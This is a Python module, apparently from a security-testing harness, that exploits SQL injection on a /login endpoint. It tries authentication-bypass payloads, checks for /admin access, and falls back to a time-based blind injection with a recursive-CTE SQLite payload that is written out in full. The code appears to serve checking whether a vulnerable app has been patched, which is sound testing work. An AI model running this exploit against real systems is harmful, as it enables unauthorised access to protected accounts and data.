"""SQL Injection en /login.

Dos tecnicas:
  1. Auth-bypass por contenido (acceso real a /admin) y marcador explicito.
  2. BLIND time-based: si lo anterior no dispara, inyecta un payload que
     fuerza un CTE recursivo costoso en SQLite y mide la latencia. Si la
     respuesta tarda mucho mas que un baseline -> inyeccion confirmada
     sin necesidad de que el output se refleje. Tras parchear (query
     parametrizada) el payload viaja como DATO -> sin delay -> no dispara.
"""
import time

from attacks import exploit

KEY = "sql"
SHARED_SESSION = True   # cada payload necesita reset de cookies

# CTE recursivo ~12M iteraciones: en SQLite vulnerable (concatenado) se
# evalua y tarda ~3-4s con overhead HTTP; parametrizado va como string
# literal y NO se evalua (sin delay -> no dispara tras el parche).
_DELAY = ("' AND 1=(SELECT count(*) FROM (WITH RECURSIVE r(i) AS "
          "(SELECT 1 UNION ALL SELECT i+1 FROM r WHERE i<12000000) "
          "SELECT i FROM r))-- -")


def _timed_post(attacker, url, username, password):
    attacker._reset_session()
    t0 = time.time()
    r = attacker._post(url, data={"username": username,
                                   "password": password},
                       allow_redirects=True)
    return r, time.time() - t0


def _median(xs):
    s = sorted(xs)
    n = len(s)
    if n == 0:
        return 0.0
    mid = n // 2
    return s[mid] if n % 2 else (s[mid - 1] + s[mid]) / 2.0


def run(attacker):
    attacker._start_clock()
    payloads = attacker.payloads(KEY)
    url = f"{attacker.base_url}/login"

    for username, password in payloads:
        attacker._reset_session()
        r = attacker._post(url, data={"username": username,
                                       "password": password},
                           allow_redirects=True)
        if r is None:
            continue
        if attacker._is_admin_accessible():
            result = attacker._ok(
                KEY, url,
                payload=f"username={username}&password={password}",
                snippet="Acceso a /admin confirmado tras payload SQLi.",
                description="Bypass de autenticacion via SQL Injection.",
                evidence={"http_status": r.status_code,
                          "admin_accessible": True,
                          "tried_payloads": len(payloads)},
            )
            # Saltar el login y leer la tabla de usuarios son severidades
            # distintas: conviene distinguirlas en el reporte.
            return exploit.attach(result, exploit.sqli_impact(attacker))
        if r.status_code == 200 and (
            "database_query" in r.text.lower()
            or "login bypass" in r.text.lower()
        ):
            return attacker._ok(
                KEY, url,
                payload=f"username={username}&password={password}",
                snippet=r.text[:200],
                description="La aplicacion reporto exito explicito.",
                evidence={"explicit_marker": True},
            )

    # ---- Refuerzo: BLIND time-based (se omite en modo fast/e2e) ----
    # Varias muestras + mediana: un pico de red puntual no debe confundirse
    # con una inyeccion. Exigimos que el MEJOR caso inyectado (min) siga muy
    # por encima del baseline mediano para confirmar.
    if not getattr(attacker, "fast", False):
        try:
            base_samples = []
            for _ in range(3):
                _, tb = _timed_post(attacker, url, "nadie_xyz", "x")
                base_samples.append(tb)
            t_base = _median(base_samples)
            inj_samples = []
            for _ in range(2):
                _, ti = _timed_post(attacker, url, "admin" + _DELAY, "x")
                inj_samples.append(ti)
            t_inj = min(inj_samples)   # caso mas conservador
            # umbral conservador y proporcional al baseline
            if t_inj > max(1.5, t_base * 3) and t_inj - t_base > 1.2:
                return attacker._ok(
                    KEY, url,
                    payload="admin' AND <CTE recursivo>-- (time-based)",
                    snippet=(f"baseline~{t_base:.2f}s "
                             f"inyeccion(min)~{t_inj:.2f}s "
                             f"(delta {t_inj - t_base:.2f}s)"),
                    description="Blind SQL Injection confirmada por "
                                "analisis de latencia (CTE recursivo).",
                    evidence={"baseline_s": round(t_base, 3),
                              "injected_s": round(t_inj, 3),
                              "samples": {"base": [round(x, 3) for x in
                                                   base_samples],
                                          "inj": [round(x, 3) for x in
                                                  inj_samples]},
                              "technique": "time-based blind"},
                    confidence="medium",
                )
        except Exception:
            pass

    return attacker._fail(KEY, url, payload=str(payloads[0]),
                          description="Sin acceso a /admin ni delay "
                                      "time-based tras payloads SQLi.")
